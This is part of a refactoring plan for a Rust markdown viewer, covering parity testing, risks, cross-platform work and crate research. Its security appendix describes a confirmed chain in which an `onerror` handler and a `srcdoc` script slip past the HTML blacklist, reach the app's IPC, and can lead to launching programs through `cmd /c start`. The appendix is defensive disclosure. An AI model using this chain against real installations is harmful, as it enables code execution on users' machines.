- `frontend/`: delete it - 27 files, ≈1.9 MB (`index.html`, `code-highlight.css`, `vendor/` with the KaTeX fonts and CM6).
- `tools/`: delete `test-ui.js`, `page-harness.js`, `build-preview.js`, `docs-screenshots.js`, `vendor-cm6*` and the page-based comparators (`compare-copy-parity.js`, `compare-native-geometry.js`, `compare-pdf-parity.js`); the page-independent fixtures (`copy-parity.md`, `unicode-parity.md`) stay.
- Verify: `cargo build --bin mdview`, `cargo test --bin mdview`, and a final `refactor.md` Phase 8 status update.

### Envelope (estimates, after Phase 1 / Phase 8)

| | today | Phase 1 | Phase 8 (target) |
|---|---|---|---|
| exe | 8.75 MB | ~6–7 MB | 5–10 MB |
| embedded assets | ≈1.4 MB | ~0.5–1.2 MB | ~0.1–0.5 MB |
| idle RAM (1 doc) | ≈306–334 MB private | ≈306–334 MB | 40–90 MB |
| build deps | + clang, NASM | rustup+MSVC | rustup+MSVC |
| runtime deps | WebView2 | WebView2 | none |
| clean build | 3m01s (BoringSSL) | 1–3 min | 1–3 min |

---

## 9. How to prove parity (the working method)

"Byte parity with an agentic port" works for **deterministic transforms**, not for pixels:

- **Byte-exact, do this:** markdown → document model; model → HTML (Phase 3); RaTeX box/SVG output vs.
  KaTeX goldens; Merman SVG vs. mermaid-cli goldens; highlight class mapping; PDF bytes for a fixed
  page size. Method: freeze a corpus, record goldens from the *current* implementation, and diff in CI.
- **Not byte-exact, measure instead:** layout and paint. Compare per-block bounding boxes (position,
  width, line count) with tolerances, plus a perceptual image diff (SSIM or % pixels over threshold).
  Assert on *line boxes* more than pixels — font hinting differs between DirectWrite and Chromium even
  when the layout is identical.
- **Measure, don't guess:** profile with `samply`/`cargo flamegraph` plus an allocation counter over
  the corpus and report before/after p50/p95 latency, peak RSS, ms/frame and ms/document. A
  performance change without a measured delta and byte parity does not ship.
- **Behaviour parity:** `tools/test-ui.js` is already a user-level specification (156 checks). Extract
  a driver interface (`click(selector)`, `type(text)`, `isVisible(selector)`, `text(selector)`) with a
  DOM implementation today and a native implementation later. Do this *before* Phase 4 — otherwise the
  suite becomes the reason you cannot move.
- **Corpus:** every repo fixture plus generated edge cases: nested/loose lists, wide tables, CJK,
  RTL/Arabic, emoji, combining marks, long unbroken URLs, 1 MB documents, math, diagrams, footnotes,
  frontmatter, images with/without dimensions, raw HTML.
- **Budgets as tests:** startup < 300 ms, idle private RAM < 90 MB, 1 MB document open < 100 ms,
  scroll 60 fps, PDF page count stable.

---

## 10. Risk register

| Risk | Impact | Mitigation |
|---|---|---|
| RaTeX/Merman diverge from KaTeX/Mermaid on the corpus | visible math/diagram differences | corpus diff is a Phase 7 exit criterion, not a hope; pin versions |
| Mermaid text measurement differs from Chromium | diagram labels shift | Merman documents this; compare against mermaid-cli, accept documented deltas |
| Print pagination diverges from Chromium | "save as PDF" changes | treat print CSS as spec; golden PDFs |
| IME regressions on Windows | editing feels broken | timebox + test with a real IME (e.g. Japanese/Chinese input) |
| IME regressions on macOS/Linux | editing feels broken | same harness per platform; the glue is per-platform (§13.2) |
| Font metrics differ | layout looks off | accept per-block tolerance; use the same families/fallbacks |
| Selection/annotation drift | silent data loss in highlights | text-index offsets + anchor tests across edits |
| Native renderer is not smaller | the stated size goal fails | measure at Phase 4; the least-RAM/runtime wins remain the reason to proceed |
| Hand-rolled raw-HTML handling | new security surface | sanitise; render unknown HTML as text by default |
| Losing Chromium's hardening | untrusted input | fuzz the parser/layout with the corpus; no JS by construction |
| An optimisation silently degrades output | wrong text/layout, failed parity | byte-parity diff + differential golden tests gate every perf change (§8.0) |
| UX drifts between phases | app feels stitched together | shared token source + full behaviour suite and visual diff at every phase exit (§8.0) |
| Cross-platform media codec gaps | video/audio missing on some platforms | detect + "open in default player" fallback (§13.3) |

---

## 11. Recommended order of work (and what not to do)

**First:**
1. Phase 0 sanitisation — the current blacklist provably passes `onerror` into a page that holds
   `window.ipc`; this is a real vulnerability, not a refactor.
2. Phase 1: delete BoringSSL; prove a clean build with rustup+MSVC only.
3. Phase 2: move highlighting to Rust — small, visible, and it exercises the "byte parity" workflow on
   a surface where parity is actually achievable.
4. Start Phase 3's model in parallel; it is the keystone and it is testable without changing the UI.
5. Stand up the `platform` module (§13) with the Windows backend only, so the cross-platform seams
   exist before the renderer lands.

**Do not do yet:**
- Do not start with a native renderer. Without the document model you would be porting HTML parsing
  semantics *and* layout at once.
- Do not pick a Rust HTML/CSS engine on the promise of "reuse the CSS"; verify it can select, edit and
  paginate before betting on it (§5 option C is still beta).
- Do not write your own Mermaid or KaTeX. Both now exist as maintained Rust crates (§6.1, §6.2);
  porting them would be the definition of rewriting a library that already exists.
- Do not chase the last megabyte of the exe with profile tricks (`panic_abort`, `build-std`) before the
  dependency work is done — the wins are an order of magnitude smaller.

---

## 12. Settled decisions

No product decision is outstanding; the plan is fixed by these:

- **Goal:** least RAM and snappy on modest hardware ("runs on a potato"), small binary, no external
  runtime beyond an optional FFmpeg, and no JavaScript once Chromium is removed. Smallest exe alone
  is not the goal — Phases 1–2 already buy most of the size win.
- **Platforms:** Windows, macOS and Linux desktop PCs. No code signing or installer is required for
  the first release.
- **Cloudflare-gated images:** may be lost; show a "Cloudflare-gated, open in browser" affordance
  instead of shipping a C++ TLS stack.
- **Raw HTML:** markdown only. A tiny allow-list (`br`, `img`, `hr`, `details`, `a`) renders with
  filtered attributes; every other raw tag is literal text. Fenced code blocks of any language,
  including `html`, keep working as code.
- **Math and diagrams:** RaTeX must match KaTeX and Merman must match the app's shipped Mermaid
  11.4.1 on the
  corpus. Divergences are fixed or shimmed with a recorded decision, never accepted silently.
- **Media:** detect media links; use a user-configured or auto-detected FFmpeg when present,
  otherwise open in the default handler. Never a broken placeholder.
- **Accessibility:** explicitly out of scope for now.
- **Parity:** byte parity is required wherever §9 says "byte-exact" (the only exception is the
  Cloudflare-gated image behaviour above); layout and paint use the tolerances in §9.
- **UX:** the renderer swap must be invisible — one token source and one behavioural contract across
  every phase (§8.0).

---

## 13. Cross-platform: what is actually Windows-only

### 13.1 The Windows-specific surface is small and enumerable

| Area | Where | Cross-platform replacement |
|---|---|---|
| Window + event loop | `tao` 0.37 (`src/main.rs`) | `winit` 0.31 (tao is a fork of an older winit) |
| WebView2 | `wry` 0.57 | removed entirely by Phase 8 |
| Tray icon | `tray-icon` 0.25 + `src/bin/mdview-tray.rs` | `tray-icon` 0.28 is already cross-platform |
| Global hotkey | `global-hotkey` 0.8 | `global-hotkey` 0.11 is already cross-platform |
| Clipboard | `windows-sys` `OpenClipboard`/`GetClipboardData` (`src/main.rs:2057-2122`) | `arboard` 3.7 |
| Open-file dialog | `windows-sys` `GetOpenFileNameW` (`src/main.rs:2168`) | `rfd` 0.18 |
| "Open in default app" | `cmd /c start "" <path>` (`src/main.rs:52`), `xdg-open` (`:58`) | `open` 5.4 |
| File-drag decode | `DragQueryFileW` (`src/main.rs:2122`) | `winit` drag-drop events |
| IME / text input | CodeMirror 6 in the page | `parley` (or `cosmic-text`) + the platform IME (TSF / IBus / TextEdit) |
| Media | Chromium codecs | §6.6 per-platform |
| Paths / config | `%APPDATA%`, `reg` query (`src/main.rs:82`) | `directories` 6.0 |
| Single instance | TCP `127.0.0.1:17842` | already portable |
| SQLite | `rusqlite` bundled | already portable |

Everything else — markdown parsing, the document model, the database, annotations, the renderer — is
portable today. That is why this is a platform layer, not a rewrite.

### 13.2 Shape: one `platform` module, three backends

```text
src/platform/{windows,macos,linux}.rs   // tray, hotkey, clipboard, dialog, open, IME glue
src/platform/mod.rs                     // the narrow trait the app actually calls
```

The trait should expose only what the app needs (`clipboard_text`, `open_path`, `pick_open_file`,
`register_hotkey`, `set_tray_icon`, `confirm_delete`) so no platform detail leaks into the document
model. Rule: `src/main.rs` and `mdview-core` must not name `windows_sys` after Phase 3.

### 13.3 Media, concretely

Media is **optional FFmpeg with a graceful fallback** on every platform (§6.6). Detect the media
link, then:

1. If the user has configured an FFmpeg path (or one is on `PATH`), decode through `ffmpeg-next` /
   `ffmpeg-sidecar` — full codec coverage without bundling anything.
2. Otherwise use the platform decoder where it exists for the common cases: Windows Media Foundation
   via `windows-sys` (zero extra bytes), macOS AVFoundation via `objc2`, Linux GStreamer via
   `gstreamer` bindings.
3. If nothing can decode the container, show the link with an "open in default player" action (the
   `open` crate) instead of a broken box.

Audio uses `symphonia` + `rodio` (pure Rust) where it covers the format. This is the one feature where
"no bloat" and "all codecs" genuinely conflict, and the answer is: never bundle codecs, always degrade
to the OS handler.

### 13.4 What cross-platform costs

- A `cargo` matrix (Windows MSVC, macOS arm64, Linux x64) in CI; the current build is one target.
- Platform-specific IME and font-fallback testing (the Parley/cosmic-text stack covers fallback, but
  the IME glue is yours).
- Code signing/notarisation is **out of scope for the first release**; unsigned direct downloads are
  accepted.
- No change to the phase order: the platform module is additive and can land during Phase 3.

---

## Appendix A — commands used

```powershell
cargo tree                                        # 416 lines
cargo tree | ...                                  # ~192 distinct crate names
cargo build --release --bin mdview                # 3m01s (recompiled BoringSSL)
Get-ChildItem target\release\*.exe                # 8.75 MB / 0.43 MB
Get-ChildItem frontend\vendor -Recurse -File      # 1.72 MB / 28 files
rg -a -c -F '<api>' frontend/index.html           # browser-API inventory
# CSS surface: extracted the <style> block, regex over property names (127 unique)
# RAM: Get-Process + PrivateMemorySize64 over mdview.exe and its WebView2 children
#       (filter by process name AND the mdview.exe.WebView2 user-data directory)
# raw asset sizes: gzip.open(<file>).read() length, compared with os.path.getsize(<file>)
```

## Appendix B — vendored assets (28 files, 1.72 MB on disk, ≈1,436 KB embedded)

```
mermaid/mermaid.min.js.gz          726.0 KB   embedded (2.45 MB raw)
codemirror.min.js.gz               171.3 KB   embedded (481 KB raw)
codemirror.min.js                  493.0 KB   build artefact (not embedded)
hljs.min.js.gz                      41.9 KB   embedded (122 KB raw)
hljs-light.css / hljs-dark.css       2.6 KB   embedded (inlined into <style>)
katex/katex.min.js.gz               74.0 KB   embedded (264 KB raw)
katex/katex.min.css.gz               3.3 KB   embedded
katex/fonts/*.woff2 (20 files)     253.7 KB   embedded
frontend/index.html                163.5 KB   embedded raw (include_str!)
```

## Appendix C — security proof (what was actually run)

1. **Renderer passthrough.** A temporary `#[test]` in `src/main.rs` called the real
   `render_markdown_to_html` on the five payloads in §7 and printed the output:
   `cargo test --bin mdview zz_probe -- --nocapture`. The outputs are quoted in §7. The test was then
   removed (`git checkout -- src/main.rs`), so the committed tree is unchanged.
2. **Browser execution.** A probe page assigned the same markup with `innerHTML` and defined a stub
   `window.ipc`; `chrome --headless=new --disable-gpu --dump-dom --virtual-time-budget=5000 <file>`
   printed `<body data-onerror="fired" data-ipc="from-iframe">` — the `onerror` handler and the
   entity-encoded `srcdoc` script both ran, and the latter reached `parent.ipc`.
3. **IPC authority.** Read `handle_ipc` (`src/main.rs:1607+`), `read_file_limited` (`:1886`),
   `fetch_url_text` (`:1908`), `open_path` (`:1661`), and `open_external` (`:47`). The handler takes
   only the JSON body; there is no origin, sender, or capability check.
4. **`start` primitive.** A temporary `.bat` that writes a marker file, launched as
   `cmd /c start "" <bat>`, spawned `cmd /K <bat>` and the marker appeared. The app's `open_external`
   uses the same `start "" <target>` form.
5. **Binary lock.** Opening `target\release\mdview.exe` for write while the app is running fails
   ("being used by another process"), which is why the isolated frontend-relink time is not reported.

## Appendix D — ecosystem research (3 Dec 2026)

Method: live Chrome via `lb.py` (Google and GitHub search), plus the crates.io and GitHub REST APIs.
Crates are quoted by their crates.io `max_version` and `updated_at`; repositories by their GitHub
`pushed_at`.

| Crate / repo | Version | Updated | Licence | Note |
|---|---|---|---|---|
| `merman` (Latias94/merman) | 0.11.0 | 2026-11-21 | MIT OR Apache-2.0 | Mermaid-compatible SVG structure (targets 12.x; the app ships 11.4.1); used by Zed |
| `mermaid-rs-renderer` (mmdr) | 0.3.1 | 2026-07-06 | MIT | 23 types; README says visual parity not guaranteed |
| `ratex-layout` / `-svg` / `-pdf` (erweixin/RaTeX) | 0.1.16 | 2026-11-16 | MIT | >99.5 % KaTeX syntax; SVG/PDF/PNG |
| `blitz` (DioxusLabs/blitz) | 0.3.0-beta.6 | 2026-11-27 | MIT OR Apache-2.0 | beta; no video/audio/select/script |
| `fulgur` | 0.41.0 | 2026-11-01 | MIT OR Apache-2.0 | HTML→PDF on blitz + krilla; pagination, tagged PDF |
| `krilla` (LaurenzV/krilla) | 0.8.2 | 2026-06-04 | MIT OR Apache-2.0 | PDF writer behind Typst |
| `parley` (linebender/parley) | 0.14.0 | 2026-12-02 | Apache-2.0 OR MIT | HarfRust + Fontique + ICU4X + Skrifa |
| `cosmic-text` | 0.19.0 | 2026-04-22 | MIT OR Apache-2.0 | 2.2k★, 11k users; selection + bidi + fallback |
| `syntect` / `two-face` | 5.3.0 / 0.5.3 | 2025-09-27 / 2026-11-28 | MIT / MIT OR Apache-2.0 | highlighting |
| `winit` / `tao` | 0.31.0-beta.4 / 0.38.0 | 2026-10-24 / 2026-11-24 | Apache-2.0 / Apache-2.0 | windowing |
| `image` / `resvg` / `usvg` | 0.25.10 / 0.50.0 / 0.50.0 | 2026-03-10 / 2026-11-11 / 2026-11-11 | MIT OR Apache-2.0 / Apache-2.0 OR MIT / Apache-2.0 OR MIT | images + SVG |
| `symphonia` / `rodio` / `cpal` | 0.6.1 / 0.23.0 / 0.18.2 | 2026-08-13 / 2026-10-11 / 2026-08-16 | MPL-2.0 / MIT OR Apache-2.0 / Apache-2.0 | audio |
| `ffmpeg-next` (zmwangx/rust-ffmpeg) | 9.1.0 | 2026 | WTFPL | maintenance-only; needs an FFmpeg build |
| `rfd` / `arboard` / `open` / `directories` | 0.18.0 / 3.7.0 / 5.4.5 / 6.0.0 | 2026-11-07 / 2026-10-15 / 2026-10-22 / 2025-01-12 | MIT / MIT OR Apache-2.0 / MIT / MIT OR Apache-2.0 | platform shims |
| `tray-icon` / `global-hotkey` | 0.28.0 / 0.11.0 | 2026-12-03 / 2026-12-03 | MIT OR Apache-2.0 / Apache-2.0 OR MIT | already cross-platform |
| `ammonia` | 4.2.5 | 2026-11-13 | MIT OR Apache-2.0 | allow-list sanitizer; pair with an html5ever tokenizer to escape unknown tags (§6.8) |
| `pulldown-cmark` / `rusqlite` | 0.13.6 / 0.43.0 | 2026-10-30 / 2026-11-15 | MIT | already in the tree |
| `vello` / `tiny-skia` / `softbuffer` / `taffy` | 0.12.0 / 0.12.0 / 0.4.8 / 0.16.1 | 2026-11-11 / 2026-02-02 / 2025-12-13 / 2026-11-30 | Apache-2.0 OR MIT / BSD-3-Clause / MIT OR Apache-2.0 / MIT | paint + layout |
| `accesskit` | 0.25.2 | 2026-10-25 | MIT OR Apache-2.0 | a11y (not in scope, §6.7) |

```powershell
# crates.io
curl.exe -H "User-Agent: mdview-research/1.0" https://crates.io/api/v1/crates/merman
# GitHub (unauthenticated; rate-limits fast — the live browser was used as fallback)
curl.exe -H "Accept: application/vnd.github+json" "https://api.github.com/search/repositories?q=mermaid+rust&sort=stars"
```
